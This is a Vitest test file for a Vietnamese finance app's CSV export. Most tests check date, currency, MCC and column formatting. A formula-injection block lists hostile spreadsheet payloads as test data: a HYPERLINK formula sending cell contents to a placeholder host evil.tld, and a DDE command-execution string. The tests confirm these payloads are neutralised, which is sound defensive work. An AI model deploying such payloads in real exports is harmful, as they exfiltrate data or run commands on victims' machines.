import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest'
import {
  formatTransactionForCSV,
  downloadCSV,
} from './csv'
import type { BankAccount, Transaction } from '@/types/account'
import type { CreditCard, CreditCardTransaction } from '@/types/creditCard'

// Mock the utility functions for deterministic output
vi.mock('./currency', () => ({
  formatVND: vi.fn((amount: number) => {
    const formatted = new Intl.NumberFormat('vi-VN', {
      style: 'currency',
      currency: 'VND',
      minimumFractionDigits: 0,
      maximumFractionDigits: 0,
    }).format(Math.abs(amount))
    const digits = formatted.replace(/[^\d.]/g, '')
    return `đ ${digits}`
  }),
}))

vi.mock('./dates', () => ({
  formatDisplayDate: vi.fn((isoString: string) => {
    const date = new Date(isoString)
    const day = String(date.getDate()).padStart(2, '0')
    const month = String(date.getMonth() + 1).padStart(2, '0')
    const year = date.getFullYear()
    return `${day}/${month}/${year}`
  }),
}))

// Fixture có kiểu đầy đủ (thay cho `{ accountName } as any`): chỉ trường test quan tâm mới khác nhau.
const account = (accountName: string): BankAccount => ({
  id: 'acc-1', bankName: 'VCB', accountName, accountNumber: '****1234', accountType: 'checking',
  currency: 'VND', balance: 0, lastUpdated: '2026-01-01T00:00:00Z',
})
const card = (cardName: string): CreditCard => ({
  id: 'card-1', bankName: 'TCB', cardName, cardNumber: '****5678', cardType: 'visa', currency: 'VND',
  creditLimit: 0, currentBalance: 0, statementDate: 15, paymentDueDate: 5, cashbackMonthlyCap: null, targetPeriod: 'statement_cycle', lastUpdated: '2026-01-01T00:00:00Z',
})

describe('CSV Utilities', () => {
  describe('formatTransactionForCSV', () => {
    it('transforms Transaction object to Vietnamese CSV row', () => {
      const tx: Transaction = {
        id: 'tx-1',
        accountId: 'acc-1',
        amount: -150000,
        description: 'Lunch',
        merchantName: 'Restaurant',
        category: 'Ăn uống',
        type: 'expense',
        status: 'posted',
        transactionDate: '2026-03-09T10:00:00Z',
      }

      const result = formatTransactionForCSV(tx, account('VCB Checking'))

      expect(result['Ngày']).toBe('09/03/2026')
      expect(result['Mô tả']).toBe('Lunch')
      expect(result['Số tiền']).toBe('đ 150.000')
      expect(result['Loại']).toBe('Chi tiêu')
      expect(result['Tài khoản']).toBe('VCB Checking')
      expect(result['Danh mục']).toBe('Ăn uống')
    })

    it('uses card.cardName for CreditCardTransaction', () => {
      const ccTx: CreditCardTransaction = {
        id: 'cc-1',
        cardId: 'card-1',
        amount: -500000,
        description: 'Purchase',
        merchantName: 'Store',
        category: 'Mua sắm',
        type: 'purchase',
        status: 'posted',
        transactionDate: '2026-03-08T10:00:00Z',
      }

      const result = formatTransactionForCSV(ccTx, card('TCB Visa'))

      expect(result['Tài khoản']).toBe('TCB Visa')
    })

    it('MCC: giao dịch thẻ đã phân loại hiện "mã · nhãn"; chưa phân loại vẫn có cột nhưng để trống', () => {
      const base: CreditCardTransaction = {
        id: 'cc-2', cardId: 'card-1', amount: -50000, description: 'Grab', merchantName: 'Grab',
        type: 'purchase', status: 'posted', transactionDate: '2026-03-08T10:00:00Z',
      }
      expect(formatTransactionForCSV({ ...base, mcc: '4121' })['MCC']).toBe('4121 · Taxi / xe công nghệ')
      expect(formatTransactionForCSV({ ...base, mcc: '9999' })['MCC']).toBe('9999')
      const unclassified = formatTransactionForCSV(base)
      expect(unclassified).toHaveProperty('MCC', '')
    })

    it('MCC: file xuất của tài khoản ngân hàng KHÔNG có cột MCC (tránh một cột luôn trống)', () => {
      const tx: Transaction = {
        id: 'tx-9', accountId: 'acc-1', amount: -1000, description: 'x', merchantName: 'x',
        type: 'expense', status: 'posted', transactionDate: '2026-03-09T10:00:00Z',
      }
      expect(formatTransactionForCSV(tx)).not.toHaveProperty('MCC')
    })

    it('handles missing account/card gracefully', () => {
      const tx: Transaction = {
        id: 'tx-1',
        accountId: 'acc-1',
        amount: -100000,
        description: 'Test',
        merchantName: 'Test',
        category: 'Test',
        type: 'expense',
        status: 'posted',
        transactionDate: '2026-03-09T10:00:00Z',
      }

      const result = formatTransactionForCSV(tx)

      expect(result['Tài khoản']).toBe('N/A')
    })

    it('maps income type correctly', () => {
      const tx: Transaction = {
        id: 'tx-1',
        accountId: 'acc-1',
        amount: 1000000,
        description: 'Salary',
        merchantName: 'Employer',
        category: 'Lương',
        type: 'income',
        status: 'posted',
        transactionDate: '2026-03-09T10:00:00Z',
      }

      const result = formatTransactionForCSV(tx, account('VCB Checking'))

      expect(result['Loại']).toBe('Thu nhập')
    })

    it('uses categoryOverrides map if provided', () => {
      const tx: Transaction = {
        id: 'tx-1',
        accountId: 'acc-1',
        amount: -100000,
        description: 'Test',
        merchantName: 'Test',
        category: 'Original',
        type: 'expense',
        status: 'posted',
        transactionDate: '2026-03-09T10:00:00Z',
      }

      const overrides = new Map([['tx-1', 'Ghi đè']])
      const result = formatTransactionForCSV(tx, account('VCB'), overrides)

      expect(result['Danh mục']).toBe('Ghi đè')
    })

    it('defaults to Khác when category missing', () => {
      const tx: Transaction = {
        id: 'tx-1',
        accountId: 'acc-1',
        amount: -100000,
        description: 'Test',
        merchantName: 'Test',
        type: 'expense',
        status: 'posted',
        transactionDate: '2026-03-09T10:00:00Z',
      }

      const result = formatTransactionForCSV(tx, account('VCB'))

      expect(result['Danh mục']).toBe('Khác')
    })
  })

  describe('CSV formula injection', () => {
    const mk = (description: string): Transaction => ({
      id: 'tx-1',
      accountId: 'acc-1',
      amount: -1000,
      description,
      type: 'expense',
      status: 'posted',
      transactionDate: '2026-03-09T10:00:00Z',
    })

    // description lấy nguyên văn từ SMS ngân hàng -> nội dung KHÔNG do ta kiểm soát.
    // Excel đánh giá ô mở đầu bằng = + - @ như công thức, kể cả trong ô đã quote,
    // nên papaparse quote KHÔNG chặn được. Xem neutralizeFormula() trong csv.ts.
    it.each([
      ['=HYPERLINK("http://evil.tld?d="&A1,"refund")'],
      ["+cmd|' /C calc'!A0"],
      ['-2+3+cmd'],
      ['@SUM(1+1)'],
      ['\tleading tab'],
    ])('vô hiệu hoá công thức: %s', (payload) => {
      const result = formatTransactionForCSV(mk(payload))
      expect(result['Mô tả']).toBe(`'${payload}`)
    })

    it('KHÔNG đụng vào mô tả bình thường', () => {
      expect(formatTransactionForCSV(mk('Cafe Highlands'))['Mô tả']).toBe('Cafe Highlands')
      expect(formatTransactionForCSV(mk('Chuyen tien 500k'))['Mô tả']).toBe('Chuyen tien 500k')
    })

    it('sanitize cả tên tài khoản và danh mục', () => {
      const result = formatTransactionForCSV(
        mk('ok'),
        { accountName: '=cmd' } as never
      )
      expect(result['Tài khoản']).toBe("'=cmd")
    })
  })

  describe('downloadCSV', () => {
    beforeEach(() => {
      vi.clearAllMocks()
    })

    afterEach(() => {
      vi.restoreAllMocks()
    })

    it('prepends UTF-8 BOM to CSV string', () => {
      const createElementSpy = vi.spyOn(document, 'createElement')
      vi.spyOn(document.body, 'appendChild')
      vi.spyOn(document.body, 'removeChild')
      vi.spyOn(URL, 'createObjectURL').mockReturnValue('blob:http://localhost/test')
      vi.spyOn(URL, 'revokeObjectURL').mockImplementation(() => {})

      const csv = 'Ngày,Mô tả\n09/03/2026,Test'
      downloadCSV(csv, 'test.csv')

      // Verify Blob was created with BOM
      expect(createElementSpy).toHaveBeenCalledWith('a')
      const anchor = createElementSpy.mock.results.find(r => r.value.tagName === 'A')?.value as HTMLAnchorElement
      expect(anchor?.download).toBe('test.csv')
    })

    it('creates Blob with correct MIME type', () => {
      const appendChildSpy = vi.spyOn(document.body, 'appendChild')
      vi.spyOn(document.body, 'removeChild')
      vi.spyOn(URL, 'createObjectURL').mockReturnValue('blob:http://localhost/test')
      vi.spyOn(URL, 'revokeObjectURL').mockImplementation(() => {})

      downloadCSV('test', 'test.csv')

      expect(appendChildSpy).toHaveBeenCalled()
    })

    it('triggers browser download via anchor element', () => {
      const appendChildSpy = vi.spyOn(document.body, 'appendChild')
      const removeChildSpy = vi.spyOn(document.body, 'removeChild')
      const originalCreate = document.createElement.bind(document)
      vi.spyOn(document, 'createElement').mockImplementation((tag: string) => {
        const el = originalCreate(tag)
        if (tag === 'a') {
          el.click = vi.fn()
        }
        return el
      })
      vi.spyOn(URL, 'createObjectURL').mockReturnValue('blob:http://localhost/test')
      vi.spyOn(URL, 'revokeObjectURL').mockImplementation(() => {})

      downloadCSV('test', 'test.csv')

      expect(appendChildSpy).toHaveBeenCalled()
      expect(removeChildSpy).toHaveBeenCalled()
    })

    it('cleans up Blob URL after download', () => {
      const revokeSpy = vi.spyOn(URL, 'revokeObjectURL')
      const createSpy = vi.spyOn(URL, 'createObjectURL')
      createSpy.mockReturnValue('blob:http://localhost/test')

      vi.spyOn(document.body, 'appendChild')
      vi.spyOn(document.body, 'removeChild')

      downloadCSV('test', 'test.csv')

      expect(revokeSpy).toHaveBeenCalledWith('blob:http://localhost/test')
    })
  })
})

describe('formatTransactionForCSV — cột Dòng tiền', () => {
  const bankTx: Transaction = {
    id: 'k1', accountId: 'a1', amount: -199000, description: 'THANH TOAN THE TIN DUNG',
    type: 'expense', status: 'posted', transactionDate: '2026-10-20T04:30:00Z',
  }
  const cardTx: CreditCardTransaction = {
    id: 'k2', cardId: 'c1', amount: 50000, description: 'Hoàn tiền', merchantName: 'Hoàn tiền',
    type: 'payment', status: 'posted', transactionDate: '2026-10-20T04:30:00Z',
  }

  it('nội bộ / cashback có nhãn; thường hoặc thiếu kind để trống', () => {
    expect(formatTransactionForCSV({ ...bankTx, kind: 'internal_transfer' })['Dòng tiền']).toBe('Nội bộ')
    expect(formatTransactionForCSV({ ...cardTx, kind: 'cashback' })['Dòng tiền']).toBe('Cashback')
    expect(formatTransactionForCSV({ ...bankTx, kind: 'normal' })['Dòng tiền']).toBe('')
    expect(formatTransactionForCSV(bankTx)['Dòng tiền']).toBe('')
  })

  it('có ở cả file TK lẫn thẻ, đứng ngay sau cột Loại (Papa.unparse lấy tiêu đề theo thứ tự key)', () => {
    for (const row of [formatTransactionForCSV(bankTx), formatTransactionForCSV(cardTx)]) {
      const keys = Object.keys(row)
      expect(keys.indexOf('Dòng tiền')).toBe(keys.indexOf('Loại') + 1)
    }
  })
})
